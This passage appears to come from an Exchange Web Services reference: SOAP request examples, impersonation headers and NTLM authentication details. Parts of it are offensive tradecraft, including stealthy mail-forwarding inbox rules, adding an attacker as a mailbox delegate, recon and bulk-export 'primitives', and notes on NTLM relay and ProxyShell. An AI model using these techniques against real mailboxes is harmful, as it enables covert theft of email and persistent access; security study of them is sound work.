        <t:Attendee><t:Mailbox><t:EmailAddress>a@contoso.com</t:EmailAddress></t:Mailbox></t:Attendee>
      </t:RequiredAttendees>
    </t:CalendarItem>
  </m:Items>
</m:CreateItem>
```

`SendMeetingInvitations` = `SendToNone` | `SendOnlyToAll` | `SendToAllAndSaveCopy` `[V]`. Times:
`xsd:dateTime`; omit `Z` and use `<t:StartTimeZone>`/`<t:EndTimeZone>` (`t:TimeZoneDefinition`) to
avoid UTC ambiguity `[V]`.

#### 2.5.6 CreateItem — Contact

```xml
<m:CreateItem>
  <m:Items>
    <t:Contact>
      <t:GivenName>Jane</t:GivenName>
      <t:Surname>Doe</t:Surname>
      <t:CompanyName>Contoso</t:CompanyName>
      <t:EmailAddresses>
        <t:Entry Key="EmailAddress1">jane@contoso.com</t:Entry>
        <t:Entry Key="EmailAddress2">j.doe@contoso.com</t:Entry>
      </t:EmailAddresses>
      <t:PhoneNumbers><t:Entry Key="BusinessPhone">+1 555 0100</t:Entry></t:PhoneNumbers>
    </t:Contact>
  </m:Items>
</m:CreateItem>
```

`Key` values: `EmailAddress1..3`, `EmailAddress1` is the "Email" field; `PhoneNumbers` keys
`BusinessPhone`, `HomePhone`, `MobilePhone`, `BusinessFax`, `OtherTelephone`. `[V]`

#### 2.5.7 UpdateItem

```xml
<m:UpdateItem ConflictResolution="AutoResolve" MessageDisposition="SaveOnly">
  <m:ItemChanges>
    <t:ItemChange>
      <t:ItemId Id="AAMk..." ChangeKey="CQAA..."/>
      <t:Updates>
        <t:SetItemField>
          <t:FieldURI FieldURI="item:Subject"/>
          <t:Message><t:Subject>new subject</t:Subject></t:Message>
        </t:SetItemField>
        <t:DeleteItemField>
          <t:FieldURI FieldURI="item:Categories"/>
        </t:DeleteItemField>
      </t:Updates>
    </t:ItemChange>
  </m:ItemChanges>
</m:UpdateItem>
```

`ConflictResolution` = `NeverOverwrite` | `AutoResolve` | `AlwaysOverwrite`.
`MessageDisposition` = `SaveOnly` | `SaveOnly`+`SendOnly`… (same enum as CreateItem). A stale
`ChangeKey` yields `ErrorIrresolvableConflict` / `ErrorInvalidChangeKey`. Empty `ChangeKey` = "last
writer wins" `[V]`.

#### 2.5.8 DeleteItem

```xml
<m:DeleteItem DeleteType="HardDelete" SendMeetingCancellations="SendToNone">
  <m:ItemIds><t:ItemId Id="AAMk..."/></m:ItemIds>
</m:DeleteItem>
```

`DeleteType` = `HardDelete` | `SoftDelete` | `MoveToDeletedItems` `[V]`.
`SendMeetingCancellations` = `SendToNone` | `SendOnlyToAll` | `SendToAllAndSaveCopy`.
`AffectedTaskOccurrences` = `AllOccurrences` | `SpecifiedOccurrenceOnly`.

#### 2.5.9 SendItem

```xml
<m:SendItem SaveItemToFolder="true">
  <m:ItemIds><t:ItemId Id="AAMk..."/></m:ItemIds>
  <m:SavedItemFolderId><t:DistinguishedFolderId Id="sentitems"/></m:SavedItemFolderId>
</m:SendItem>
```

#### 2.5.10 MoveItem / CopyItem

```xml
<m:MoveItem>
  <m:ToFolderId><t:DistinguishedFolderId Id="deleteditems"/></m:ToFolderId>
  <m:ItemIds><t:ItemId Id="AAMk..."/></m:ItemIds>
</m:MoveItem>

<m:CopyItem>
  <m:ToFolderId><t:FolderId Id="AAMkAD..."/></m:ToFolderId>
  <m:ItemIds><t:ItemId Id="AAMk..."/></m:ItemIds>
</m:CopyItem>
```

Batch by adding more `<t:ItemId>`: one response message per item, `ResponseClass` per item.

#### 2.5.11 Subscribe / GetEvents (pull + streaming)

Pull `[V]`:

```xml
<m:Subscribe>
  <m:PullSubscriptionRequest>
    <t:FolderIds><t:DistinguishedFolderId Id="inbox"/></t:FolderIds>
    <t:EventTypes><t:EventType>NewMailEvent</t:EventType><t:EventType>CreatedEvent</t:EventType></t:EventTypes>
    <t:Timeout>30</t:Timeout>          <!-- minutes; max 1440 -->
  </m:PullSubscriptionRequest>
</m:Subscribe>

<m:GetEvents>
  <m:SubscriptionId>VGhl...</m:SubscriptionId>
  <m:Watermark>AQAA...</m:Watermark>
</m:GetEvents>
```

Streaming `[V]`: `<m:StreamingSubscriptionRequest>` with the same `FolderIds`/`EventTypes`; then
`GetStreamingEvents` with `<m:SubscriptionIds>`, `<m:ConnectionTimeout>` (1–30 min), and
`<m:MaxNotificationHits>`. Event types: `CopiedEvent`, `CreatedEvent`, `DeletedEvent`,
`ModifiedEvent`, `MovedEvent`, `NewMailEvent`, `FreeBusyChangedEvent`, `StatusEvent`.
Subscriptions are **affinity-bound** to the backend CAS/MBX — set `X-AnchorMailbox` +
`X-PreferServerAffinity: true` and replay the returned `X-BackEndCookie` (see §3.5).

#### 2.5.12 SyncFolderItems

`[V]` Learn "SyncFolderItems operation":

```xml
<m:SyncFolderItems>
  <m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape>
  <m:SyncFolderId><t:DistinguishedFolderId Id="sentitems"/></m:SyncFolderId>
  <m:SyncState>AEbJ94eMOAAA=</m:SyncState>       <!-- omit on first sync -->
  <m:Ignore><t:ItemId Id="AQApAHRAA=="/></m:Ignore>  <!-- optional, max 512 -->
  <m:MaxChangesReturned>100</m:MaxChangesReturned>   <!-- 1..512 -->
</m:SyncFolderItems>
```

State semantics:

- `SyncState` is an **opaque, server-generated, per-folder** token (base64-ish blob). Persist it
  verbatim; never construct, decode, or reuse it across folders/mailboxes.
- First sync = omit `SyncState` → server returns **all** current items (minus `Ignore`) as
  `<t:Create>` changes, capped at 512.
- Response `<m:SyncState>` must replace the stored state **only after** you have fully processed the
  batch. Response also carries `<m:IncludesLastItemInRange>true|false`.
- If `IncludesLastItemInRange="false"`, immediately re-issue `SyncFolderItems` with the **new**
  `SyncState` and no `Ignore` until it is `true`.
- Hard cap: **512 changes per call** `[V]`; larger backlogs need repeated calls.
- Changes arrive as `<t:Create>`, `<t:Update>`, `<t:Delete>`, and (2010+) `<t:ReadFlagChange>`.
  `Update` returns the changed item shape, not a diff.
- Invalid/expired/flushed state → `ErrorInvalidSyncStateData`; recovery is a full resync (drop state,
  re-sync without `SyncState`). Exchange may also return `ErrorSyncStateNotFound`.
- Deleting the folder or moving the mailbox invalidates state.
- Not supported against Office 365 Group mailboxes or public folders `[V]`.

`SyncFolderHierarchy` is the folder-tree analogue (same state rules, `SyncFolderHierarchy` /
`m:SyncFolderId` omitted on first call).

#### 2.5.13 ResolveNames / ExpandDL

```xml
<m:ResolveNames ReturnFullContactData="true" SearchScope="ActiveDirectory">
  <m:UnresolvedEntry>jdoe</m:UnresolvedEntry>
</m:ResolveNames>

<m:ExpandDL>
  <m:Mailbox><t:EmailAddress>allstaff@contoso.com</t:EmailAddress></m:Mailbox>
</m:ExpandDL>
```

`SearchScope` = `ActiveDirectory` | `Contacts` | `ActiveDirectoryContacts` | `ContactsActiveDirectory`
`[V]`. `ResolveNames` accepts a partial name, SMTP address, or `LegacyDN`; max 100 unresolved entries
per call; returns `t:Resolution` with `Mailbox`/`Contact`. `ExpandDL` requires the DL to have a
resolvable SMTP address and returns `t:DLExpansion` (may be paged via `MaxEntriesReturned`? — not
available; server truncates) `[V]`.

#### 2.5.14 FindPeople

```xml
<m:FindPeople>
  <m:PersonaShape><t:BaseShape>IdOnly</t:BaseShape>
    <t:AdditionalProperties><t:FieldURI FieldURI="persona:EmailAddress"/></t:AdditionalProperties>
  </m:PersonaShape>
  <m:IndexedPageItemView MaxEntriesReturned="50" Offset="0" BasePoint="Beginning"/>
  <m:ParentFolderId><t:DistinguishedFolderId Id="contacts"/></m:ParentFolderId>
  <m:QueryString>jane</m:QueryString>
</m:FindPeople>
```

Exchange 2013+. `<m:ParentFolderId>` (a DistinguishedFolderId, typically `contacts` or
`msgfolderroot`) scopes the search; `<m:QueryString>` is the AQS query. Requires
`RequestServerVersion >= Exchange2013`, otherwise `ErrorInvalidServerVersion`. Returns
`t:Persona` objects (aggregated contact + GAL data) — `PersonaId`, `EmailAddress`, `DisplayName`,
`GivenName`, `Surname`, `CompanyName`, `PersonaType` (`Person`/`DistributionList`/`ImplicitContact`).
Paged with `IndexedPageItemView`, same offset semantics as `FindItem`. `[V]`

#### 2.5.15 OOF: GetUserOofSettings / SetUserOofSettings

`[V]` Learn (note the `…Request` element names):

```xml
<m:GetUserOofSettingsRequest>
  <t:Mailbox><t:Address>user@contoso.com</t:Address></t:Mailbox>
</m:GetUserOofSettingsRequest>

<m:SetUserOofSettingsRequest>
  <t:Mailbox><t:Address>user@contoso.com</t:Address></t:Mailbox>
  <t:UserOofSettings>
    <t:OofState>Enabled</t:OofState>
    <t:ExternalAudience>All</t:ExternalAudience>
    <t:Duration><t:StartTime>2026-01-01T00:00:00</t:StartTime><t:EndTime>2026-01-05T00:00:00</t:EndTime></t:Duration>
    <t:InternalReply><t:Message>internal</t:Message></t:InternalReply>
    <t:ExternalReply><t:Message>external</t:Message></t:ExternalReply>
  </t:UserOofSettings>
</m:SetUserOofSettingsRequest>
```

`OofState` = `Disabled` | `Enabled` | `Scheduled`; `ExternalAudience` = `None` | `Known` | `All`.
`SetUserOofSettings` needs `RequestServerVersion >= Exchange2007_SP1`; `UserOofSettings` is a
`types` element, `Mailbox/Address` is `types:Address` (not `EmailAddress`).

#### 2.5.16 Inbox rules — UpdateInboxRules (CreateRuleOperation)

`[V]` Learn "UpdateInboxRules (Create Rule) request example" (verbatim):

```xml
<m:UpdateInboxRules>
  <m:RemoveOutlookRuleBlob>true</m:RemoveOutlookRuleBlob>
  <m:Operations>
    <t:CreateRuleOperation>
      <t:Rule>
        <t:DisplayName>MoveInterestingToJunk</t:DisplayName>
        <t:Priority>1</t:Priority>
        <t:IsEnabled>true</t:IsEnabled>
        <t:Conditions>
          <t:ContainsSubjectStrings><t:String>Interesting</t:String></t:ContainsSubjectStrings>
        </t:Conditions>
        <t:Exceptions/>
        <t:Actions>
          <t:MoveToFolder><t:DistinguishedFolderId Id="junkemail"/></t:MoveToFolder>
        </t:Actions>
      </t:Rule>
    </t:CreateRuleOperation>
  </m:Operations>
</m:UpdateInboxRules>
```

Set/Delete use `<t:SetRuleOperation><t:Rule>` and `<t:DeleteRuleOperation><t:RuleId>` `[V]`.

Attacker-relevant `Actions` children (server-side, silent forwarding/exfil): `ForwardToRecipients`,
`RedirectToRecipients`, `ForwardAsAttachmentToRecipients`, `MoveToFolder`, `CopyToFolder`,
`Delete`, `MarkAsRead`, `AssignCategories`, `StopProcessingRules`, `ServerReplyWithMessage`.
`Conditions`: `FromAddresses`, `SentToAddresses`, `ContainsSubjectStrings`, `ContainsBodyStrings`,
`ContainsSenderStrings`, `ContainsRecipientStrings`, `FromConnectedAccounts`,
`HasAttachments`, `Importance`, `MessageClassification`, `SentOnlyToMe`, `MyNameInToBox` etc. `[V]`

Operational notes: `RemoveOutlookRuleBlob=true` destroys Outlook client-side rules `[V]` (documented
warning) — set `false` for stealth. Rules are stored in the FAI of the Inbox. `GetInboxRules`
requires `MailboxSmtpAddress`; `UpdateInboxRules` applies to the authenticated (or impersonated)
mailbox only.

#### 2.5.17 GetDelegate / AddDelegate / RemoveDelegate

`[V]` Learn "GetDelegate operation":

```xml
<m:GetDelegate IncludePermissions="true">
  <m:Mailbox><t:EmailAddress>user3@example.com</t:EmailAddress></m:Mailbox>
</m:GetDelegate>

<m:AddDelegate>
  <m:Mailbox><t:EmailAddress>owner@contoso.com</t:EmailAddress></m:Mailbox>
  <m:DelegateUsers>
    <t:DelegateUser>
      <t:UserId><t:PrimarySmtpAddress>attacker@contoso.com</t:PrimarySmtpAddress></t:UserId>
      <t:DelegatePermissions>
        <t:CalendarFolderPermissionLevel>Editor</t:CalendarFolderPermissionLevel>
        <t:InboxFolderPermissionLevel>Editor</t:InboxFolderPermissionLevel>
        <t:ContactsFolderPermissionLevel>Editor</t:ContactsFolderPermissionLevel>
        <t:TasksFolderPermissionLevel>Editor</t:TasksFolderPermissionLevel>
        <t:NotesFolderPermissionLevel>Editor</t:NotesFolderPermissionLevel>
        <t:JournalFolderPermissionLevel>Editor</t:JournalFolderPermissionLevel>
      </t:DelegatePermissions>
      <t:ReceiveCopiesOfMeetingMessages>true</t:ReceiveCopiesOfMeetingMessages>
      <t:ViewPrivateItems>true</t:ViewPrivateItems>
    </t:DelegateUser>
  </m:DelegateUsers>
  <m:DeliverMeetingRequests>DelegatesAndMe</m:DeliverMeetingRequests>
</m:AddDelegate>

<m:RemoveDelegate>
  <m:Mailbox><t:EmailAddress>owner@contoso.com</t:EmailAddress></m:Mailbox>
  <m:UserIds><t:UserId><t:PrimarySmtpAddress>attacker@contoso.com</t:PrimarySmtpAddress></t:UserId></m:UserIds>
</m:RemoveDelegate>
```

`DelegatePermissions` children are **six fixed elements**, one per default folder — not a generic
`Folder`/`PermissionLevel` pair `[V]` Learn "DelegatePermissions": `CalendarFolderPermissionLevel`,
`TasksFolderPermissionLevel`, `InboxFolderPermissionLevel`, `ContactsFolderPermissionLevel`,
`NotesFolderPermissionLevel`, `JournalFolderPermissionLevel`.

`PermissionLevel` = `None|Owner|PublishingEditor|Editor|PublishingAuthor|Author|NoneditingAuthor|
Reviewer|Contributor|Custom`; `DeliverMeetingRequests` = `DelegatesOnly|DelegatesAndMe|
DelegatesAndSendInformationToMe|NoForward`. `[V]`

Note the asymmetry that matters offensively `[O]`: `AddDelegate` reaches Calendar/Inbox/Contacts/
Tasks/Notes/Journal of the target (full item read/write at `Editor`), but **not** "Send As" and not
arbitrary subfolders / Recoverable Items. Full mailbox-level access (`Add-MailboxPermission
- AccessRights FullAccess` + `Send-As`) is an Exchange PowerShell operation, not EWS.

#### 2.5.18 GetMailTips

`[V]` Learn (verbatim):

```xml
<m:GetMailTips>
  <m:SendingAs><t:EmailAddress>user1@contoso.com</t:EmailAddress><t:RoutingType>SMTP</t:RoutingType></m:SendingAs>
  <m:Recipients>
    <t:Mailbox><t:EmailAddress>user2@contoso.com</t:EmailAddress><t:RoutingType>SMTP</t:RoutingType></t:Mailbox>
  </m:Recipients>
  <m:MailTipsRequested>All</m:MailTipsRequested>
</m:GetMailTips>
```

`MailTipsRequested` = `All` | `OutOfOfficeMessage` | `MailboxFullStatus` | `CustomMailTip` |
`ExternalMemberCount` | `TotalMemberCount` | `MaxMessageSize` | `DeliveryRestriction` |
`ModerationStatus` | `InvalidRecipientStatus` | `InvalidRecipient`. Max 100 recipients. Requires
`Exchange2010`. `OutOfOfficeMessage` (OOF text) and `InvalidRecipient` are the useful recon outputs;
`TotalMemberCount`/`ExternalMemberCount` leaks DL sizes.

#### 2.5.19 GetUserAvailability

```xml
<m:GetUserAvailabilityRequest>
  <t:TimeZone>
    <t:Bias>0</t:Bias>
    <t:StandardTime><t:Bias>0</t:Bias><t:Time>02:00:00</t:Time><t:DayOrder>5</t:DayOrder><t:Month>10</t:Month><t:DayOfWeek>Sunday</t:DayOfWeek></t:StandardTime>
    <t:DaylightTime><t:Bias>-60</t:Bias><t:Time>02:00:00</t:Time><t:DayOrder>1</t:DayOrder><t:Month>4</t:Month><t:DayOfWeek>Sunday</t:DayOfWeek></t:DaylightTime>
  </t:TimeZone>
  <m:MailboxDataArray>
    <t:MailboxData>
      <t:Email><t:Address>victim@contoso.com</t:Address></t:Email>
      <t:AttendeeType>Required</t:AttendeeType>
      <t:ExcludeConflicts>false</t:ExcludeConflicts>
    </t:MailboxData>
  </m:MailboxDataArray>
  <m:FreeBusyViewOptions>
    <t:TimeWindow><t:StartTime>2026-01-01T00:00:00</t:StartTime><t:EndTime>2026-01-02T00:00:00</t:EndTime></t:TimeWindow>
    <t:MergedFreeBusyIntervalInMinutes>30</t:MergedFreeBusyIntervalInMinutes>
    <t:RequestedView>Detailed</t:RequestedView>
  </m:FreeBusyViewOptions>
</m:GetUserAvailabilityRequest>
```

`[V]` Learn "GetUserAvailability operation": element name is **`GetUserAvailabilityRequest`**;
child order is `TimeZone`, `MailboxDataArray`, then `FreeBusyViewOptions` and/or
`SuggestionsViewOptions`. `<t:MailboxData>` uses `<t:Email><t:Address>` — **not** `EmailAddress`.
`TimeZone` is mandatory (`t:TimeZone` with `Bias`/`StandardTime`/`DaylightTime`) — omitting it yields
`ErrorInvalidRequest`.

`RequestedView` = `None|MergedOnly|FreeBusy|Detailed`; `AttendeeType` =
`Required|Optional|Resource`. `Detailed` returns `CalendarEventArray` with **subject, location and
organizer** of every meeting — strong recon primitive. `[V]`

#### 2.5.20 ConvertId

```xml
<m:ConvertId DestinationFormat="EwsId">
  <m:SourceIds>
    <t:AlternateId Format="OwaId" Id="AAMkAD..." Mailbox="user@contoso.com"/>
  </m:SourceIds>
</m:ConvertId>
```

`DestinationFormat` (and `AlternateId/@Format`) = `EwsId` | `EwsLegacyId` | `EntryId` |
`HexEntryId` | `StoreId` | `OwaId` `[V]`. One source id per call in practice; batch multiple
`<t:AlternateId>` only if all share `Format`/`Mailbox`.

#### 2.5.21 GetAttachment / CreateAttachment

```xml
<m:GetAttachment>
  <m:AttachmentIds><t:AttachmentId Id="AAMkAD..."/></m:AttachmentIds>
</m:GetAttachment>
```

Response: `<t:FileAttachment>` with `<t:Name>`, `<t:ContentType>`, `<t:Size>`, `<t:Content>`
(base64) or `<t:ContentLocation>` for reference attachments; `<t:ItemAttachment>` inline item.
`<t:AttachmentId>` also carries `RootItemId`/`RootItemChangeKey` attributes when returned by
`GetItem` `[V]`.

```xml
<m:CreateAttachment>
  <m:ParentItemId Id="AAMkAD..."/>
  <m:Attachments>
    <t:FileAttachment>
      <t:Name>report.pdf</t:Name>
      <t:ContentType>application/pdf</t:ContentType>
      <t:Content>JVBERi0xLjQK...</t:Content>
    </t:FileAttachment>
  </m:Attachments>
</m:CreateAttachment>
```

Max inline attachment content per call is bounded by `maxRequestLength` on the EWS vdir (default
~35 MB → base64 ~26 MB raw). Larger files need chunked upload via
`<t:ContentStream>`? — not in EWS; use `UploadItems` or MAPI/HTTP instead `[O]`.

#### 2.5.22 GetRoomLists / GetRooms

```xml
<m:GetRoomLists/>

<m:GetRooms>
  <m:RoomList><t:EmailAddress>rooms@contoso.com</t:EmailAddress></m:RoomList>
</m:GetRooms>
```

`GetRoomLists` (no arguments) returns `<t:RoomList><t:Name/><t:EmailAddress/></t:RoomList>`;
`GetRooms` takes a `RoomList` mailbox and returns `<t:Room>` entries. Requires `Exchange2010`. `[V]`

#### 2.5.23 FindConversation / GetConversationItems

```xml
<m:FindConversation>
  <m:IndexedPageItemView MaxEntriesReturned="50" Offset="0" BasePoint="Beginning"/>
  <m:SortOrder><t:FieldOrder Order="Descending"><t:FieldURI FieldURI="conversation:LastDeliveryTime"/></t:FieldOrder></m:SortOrder>
  <m:ParentFolderId><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderId>
</m:FindConversation>

<m:GetConversationItems>
  <m:ItemShape><t:BaseShape>IdOnly</t:BaseShape></m:ItemShape>
  <m:Folders><t:DistinguishedFolderId Id="inbox"/></m:Folders>
  <m:Conversations>
    <t:Conversation><t:ConversationId Id="AAQkAD..."/></t:Conversation>
  </m:Conversations>
  <m:MaxItemsToReturn>50</m:MaxItemsToReturn>
</m:GetConversationItems>
```

Both `Exchange2013+`. `FindConversation` can also be scoped with `<m:QueryString>`; it rejects
`ParentFolderId` + `QueryString` combinations in some builds `[V]`. `GetConversationItems` returns
`<t:ConversationResponse>` with `<t:ConversationNode>` items and `<t:ConversationId>` with
`SyncState` for incremental thread sync (`<m:SyncState>` accepted on later calls).

#### 2.5.24 ExportItems (bulk exfil primitive)

`[S]` exchangelib `services/export_items.py`, `[V]` Learn "ExportItems operation":

```xml
<m:ExportItems>
  <m:ItemIds>
    <t:ItemId Id="AAMkAD..."/>
    <t:ItemId Id="AAMkAE..."/>
  </m:ItemIds>
</m:ExportItems>
```

Response per item: `<m:Data>` containing an **opaque base64 blob** — the item serialised in the
`[MS-OXWSBTRN]` bulk-transfer format (a `PCL`/`FXT`-style stream, *not* MIME, *not* MSG). This blob
is exactly what `UploadItems` consumes, so Export→Upload is a mailbox-to-mailbox copy primitive that
preserves MAPI properties. Chunk the request (exchangelib batches 100 ids) or you will hit
`ErrorMessageSizeExceeded`.

#### 2.5.25 UploadItems

`[S]` exchangelib `services/upload_items.py`:

```xml
<m:UploadItems>
  <m:Items>
    <t:Item CreateAction="CreateNew" IsAssociated="false">
      <t:ParentFolderId Id="AAMkAD...=" ChangeKey="AQAA..."/>
      <t:Data>base64-blob-from-ExportItems</t:Data>
    </t:Item>
    <t:Item CreateAction="Update">
      <t:ParentFolderId Id="AAMkAD..."/>
      <t:ItemId Id="AAMkAE..."/>
      <t:Data>base64-blob</t:Data>
    </t:Item>
  </m:Items>
</m:UploadItems>
```

`CreateAction` = `CreateNew` | `Update` (`UpdateOrCreate` exists in the schema but exchangelib notes
it as unimplemented). Requires `Exchange2010_SP1`+.

### 2.6 `ExchangeImpersonation` SOAP header

`[V]` Learn "ExchangeImpersonation" / "ConnectingSID":

```xml
<soap:Header>
  <t:ExchangeImpersonation>
    <t:ConnectingSID>
      <t:PrimarySmtpAddress>target@contoso.com</t:PrimarySmtpAddress>
      <!-- exactly one of: -->
      <!-- <t:SmtpAddress>target@contoso.com</t:SmtpAddress> -->
      <!-- <t:PrincipalName>target@contoso.com</t:PrincipalName> -->
      <!-- <t:SID>S-1-5-21-1111111111-2222222222-3333333333-1105</t:SID> -->
    </t:ConnectingSID>
  </t:ExchangeImpersonation>
</soap:Header>
```

- Requires the caller to hold `ms-exch-impersonation` (CAS) **and** `ms-exch-MayImpersonate` (target
  mailbox DB or user object) `[V]`. In RBAC terms: the `ApplicationImpersonation` management role `[O]`.
- `SID` is SDDL form (`O:S-1-5-21-...` accepted in some builds; plain `S-1-5-21-...` is the safe form) `[V]`.
- `PrimarySmtpAddress`/`SmtpAddress` cost an extra AD lookup — prefer `SID`/`PrincipalName` `[V]`.
- Impersonation is *not* the same as delegation: it is total mailbox access (all folders, all items),
  and it does **not** apply to `GetUserOofSettings`? — it does; but it does **not** grant
  `GetDelegate`/`AddDelegate` cross-mailbox rights (`AddDelegate` acts on `<m:Mailbox>`, not the
  impersonated context) `[O]`.
- Impersonation plus `X-AnchorMailbox` = same value is required for correct CAS→MBX affinity at scale
  (`[V]` Microsoft blog "Managing Affinity for EWS Impersonation…").

### 2.7 HTTP headers that change EWS behaviour

| Header | Direction | Effect |
|---|---|---|
| `X-AnchorMailbox: <smtp\|legacyDN\|SID>` | request | Tells the CAS which mailbox DB the request belongs to → routes directly to the right MBX, avoiding a double-hop proxy. Must match the `ExchangeImpersonation/ConnectingSID` value when impersonating. `[V]` |
| `X-PreferServerAffinity: true` | request | Requests a sticky backend; response returns `X-BackEndCookie` (or `X-BackEndOverrideCookie`) which must be replayed on subsequent requests (subscriptions, streaming events). `[V]`/`[O]` |
| `X-BackEndCookie` / `X-BackEndOverrideCookie` | response→request | Affinity cookie (not an auth cookie). `[O]` |
| `X-OWA-ExplicitLogonUser: <smtp>` | request | Binds the request to an explicit-logon mailbox (OWA/ECP/EWS front-end). Confirmed name in OWASSRF detection rules (`X-OWA-ExplicitLogonUser: owa/mastermailbox@outlook.com`). Some tooling/posts truncate it to `X-OWA-ExplicitLogon` — **the confirmed spelling is `…LogonUser`**. `[O]` |
| `X-DiagInfo` | response | Backend MBX/CAS identifier — tells you which server actually served the request. `[V]` |
| `X-FEServer`, `X-BEServer`, `X-CalculatedBETarget` | response | Front-end / back-end / calculated target FQDNs. `[O]` |
| `X-EWS-TargetVersion` | request | Used internally on CAS→MBX proxied requests to pin the schema version. `[O]` |
| `X-EWS-Impersonate` | — | **No such header is defined** in any MS-OXWS* spec, and no primary source could be located. EWS impersonation is the SOAP header above; explicit-logon targeting is URL-path/`X-OWA-ExplicitLogonUser`. Treat any reference to `X-EWS-Impersonate` as a conflation. `[?]` |
| `X-Rps-CAT` | query/header | Exchange "Common Access Token" used by the PowerShell backend module and (as `X-Rps-CAT` query param) by ProxyShell. See §10. `[O]` |
| `X-CommonAccessToken` | request header | Access token header checked by `RemotePowershellBackendCmdletProxyModule`; when absent, the token is read from the `X-Rps-CAT` query parameter. `[O]` |

### 2.8 `/EWS/Exchange.asmx` vs `/ews/exchange.asmx?`

- Case: identical (IIS is case-insensitive). `[V]`
- Trailing `?` with empty query: identical routing; the only observable difference is in logs,
  caching keys and in front-end proxy code that reconstructs the target URL from
  `Request.Url.AbsoluteUri`. `[O]`
- `?` **is** security-relevant in one place: Exchange's path-confusion handling of
  `/autodiscover/autodiscover.json?<explicit-logon-token>` (ProxyShell) relies on the front end
  stripping the explicit-logon token out of the absolute URI while the query survives. Adding/
  removing `?` changes what the backend receives. `[O]`
- `/EWS/Exchange.asmx/` (trailing slash) or `/EWS/Exchange.asmx/foo` → HTTP 404 from the ASMX
  handler; EWS has no path-info routes. `[O]`
- `/EWS/` alone → 403/404 (directory browsing denied). `[O]`

### 2.9 Paging summary

| Mechanism | Element | Notes |
|---|---|---|
| Offset paging | `IndexedPageItemView MaxEntriesReturned Offset BasePoint` | `BasePoint` = `Beginning` (forward) or `End` (backward; offset treated as negative). Works with `FindItem` and `FindConversation`. `[V]` |
| Fractional paging | `FractionalPageItemView MaxEntriesReturned Offset BasePoint` | `Offset` = fraction (0.0–1.0) of the result set. `[V]` |
| Calendar | `CalendarView StartDate EndDate MaxEntriesReturned` | Expands recurrences. `[V]` |
| Contacts | `ContactsView InitialNameResolution MaxEntriesReturned` | Alphabetical windows. `[V]` |
| Sync | `SyncFolderItems MaxChangesReturned` + `SyncState` | Stateful, 512 max. |
| Search | `FindItem` returns `TotalItemsInView` + `IncludesLastItemInRange` | Loop until `IncludesLastItemInRange=true`; `TotalItemsInView` is exact for `Shallow` only. `[V]` |

Backward paging arithmetic `[V]`: with N items and offset k from `End`, the window ends at N−k; the
next request uses offset k + (returned count).

---

## 3. EWS authentication

### 3.1 Methods

| Method | Header | Notes |
|---|---|---|
| Basic | `Authorization: Basic base64(user:pass)` | Must be enabled explicitly on the EWS vdir (`Set-WebServicesVirtualDirectory -BasicAuthentication $true`). `user` may be `DOMAIN\user`, `user@domain`, or bare `user`. Cleartext — only over TLS. `[V]` |
| NTLM | `Authorization: NTLM <b64>` | Default for on-prem EWS (Windows Integrated). Multi-leg (see 3.2). |
| Negotiate/Kerberos | `Authorization: Negotiate <b64 SPNEGO>` | Default alongside NTLM. SPN is `HTTP/<fqdn>`; requires the client to have a ticket for the CAS. `[V]` |
| OAuth 2.0 | `Authorization: Bearer <access_token>` | Exchange 2013 CU5+/2016+ with `Exchange Online` or hybrid; on-prem needs `OAuth` configured via `Set-OrganizationConfig`/`Auth Server`+`Auth Certificate`. EWS then requires `RequestServerVersion >= Exchange2013_SP1` and impersonation via `ExchangeImpersonation` (no more Basic over OAuth). `[V]` |
| Certificate | TLS client cert | Used by EAS/`/mapi` in modern auth setups. `[V]` |

### 3.2 The NTLM handshake as implemented by `requests_ntlm`

`[S]` `requests-ntlm/requests_ntlm.py` (v1.3.x):

1. `HttpNtlmAuth.__call__` forces `Connection: Keep-Alive` (NTLM authenticates the **connection**,
   not the request) and registers a `response` hook. No credentials are pre-sent.
2. First request → `401`, `WWW-Authenticate: NTLM` (or `Negotiate`).
3. `retry_using_http_NTLM_auth()` re-sends the original request with
   `Authorization: NTLM <Type1 NEGOTIATE>` (`spnego.client(...)`, `NegotiateOptions.use_ntlm` when the
   server offered `Negotiate`).
4. Server → `401`, `WWW-Authenticate: NTLM <Type2 CHALLENGE>`.
5. Client computes `Type3 AUTHENTICATE` and re-sends → final response (200 or 401).
6. `_auth_type_from_header()` **prefers NTLM over Negotiate** if both are offered.
7. If `send_cbt=True` (default) and the connection is TLS, the DER cert hash is fetched from the raw
   socket (`response.raw._fp.fp.raw._sock.getpeercert(True)`) and used as an NTLMv2 Channel Binding
   Token — this is what makes relay work against EPA/CBT-hardened IIS.
8. On success `HttpNtlmAuth.session_security` is a `ShimSessionSecurity` exposing
   `wrap()/unwrap()/get_signature()/verify_signature()` — i.e. NTLM **sign/seal**. Required if you
   then speak a protocol that demands message integrity (RPC/HTTP, see §8).
9. `407 Proxy-Authenticate` is handled by the same path with `Proxy-Authorization`.
10. Every response replaces `self.session_security`; a 401 on a *later* request re-runs the handshake
    (connection was dropped).

Python usage:

```python
import requests
from requests_ntlm import HttpNtlmAuth

s = requests.Session()
s.auth = HttpNtlmAuth(r"CONTOSO\user", "password", send_cbt=True)
r = s.post("https://mail.contoso.com/EWS/Exchange.asmx", data=soap, verify=False, timeout=30)
```

Kerberos alternatives: `requests-gssapi` (`HTTPSPNEGOAuth()`), `requests-kerberos` (legacy),
`requests_negotiate_sspi` (Windows SSPI). `spnego`/`pyspnego` can also build the raw tokens if you
need to control the exchange manually.

### 3.3 401 / `WWW-Authenticate` negotiation

Typical on-prem CAS response to an unauthenticated EWS POST `[O]`:

```
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Negotiate
WWW-Authenticate: NTLM
X-FEServer: CAS01
X-DiagInfo: CAS01
Server: Microsoft-IIS/10.0
```

- Two separate `WWW-Authenticate` headers (not one comma-joined) — iterate `r.headers.getlist` in
  urllib3 / `r.raw.headers.getlist('WWW-Authenticate')`.
- Basic-only vdirs return `WWW-Authenticate: Basic realm="..."`; OAuth-only vdirs return `Bearer`.
- `Negotiate` first means Kerberos/SPNEGO is available; the NTLMSSP `CHALLENGE` embedded in the
  second leg leaks the domain (see §1.4).
- 403 (not 401) after successful auth = authenticated but not authorized (missing
  `ApplicationImpersonation`, or the mailbox is on an unavailable DB). 503 usually means the CAS
  cannot reach the MBX.
- Exchange rate-limits/back-off: `X-RateLimit-*`? not on EWS; you get `ErrorServerBusy` with
  `BackOffMilliseconds` inside the SOAP body instead `[V]`.

### 3.4 Basic vs NTLM practical differences

- Basic over `/EWS/Exchange.asmx` works against a *single* CAS; there is no NTLM connection
